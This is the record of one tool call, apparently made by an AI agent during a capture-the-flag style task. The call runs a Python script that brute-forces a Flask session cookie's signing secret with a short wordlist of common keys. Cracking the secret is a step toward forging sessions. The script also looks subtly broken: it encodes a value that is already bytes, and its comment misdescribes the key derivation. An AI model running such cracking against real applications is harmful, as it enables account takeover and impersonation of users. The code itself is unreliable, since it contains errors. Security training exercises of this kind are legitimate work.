# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport base64, hashlib, hmac, itertools, json\ntok = \"eyJ1c2VyX2lkIjoxMDAzMn0.aw0ZVg.OctH5hbJs3g-yrk0Ny-uwFZ8pXQ\"\npayload, ts, sig = tok.split('.')\ndef sign(val, key):\n    # flask itsdangerous: HMAC-SHA1, key derivation sha1(key + b'cookie-signature')\n    dk = hashlib.sha1(key.encode() + b'cookie-signature').digest()\n    mac = hmac.new(dk, val.encode(), hashlib.sha1).digest()\n    return base64.urlsafe_b64encode(mac).rstrip(b'=')\nval = f\"{payload}.{ts}\".encode()\nkeys = [\"secret\",\"secret_key\",\"supersecret\",\"flag\",\"dev\",\"test\",\"password\",\"trading\",\"tradingplatform\",\"key\",\"changeme\",\"s3cr3t\",\"secretkey\",\"session\",\"admin\",\"123456\",\"qwerty\",\"letmein\",\"default\",\"flask\",\"django\",\"app\",\"my-secret-key\",\"this-is-a-secret\",\"cTF\",\"ctf\"]\nfor k in keys:\n    if sign(val,k).decode() == sig:\n        print(\"FOUND\", k); break\nelse:\n    print(\"not found\")\nEOF"},"identifier":"crack_flask_secret"}
```

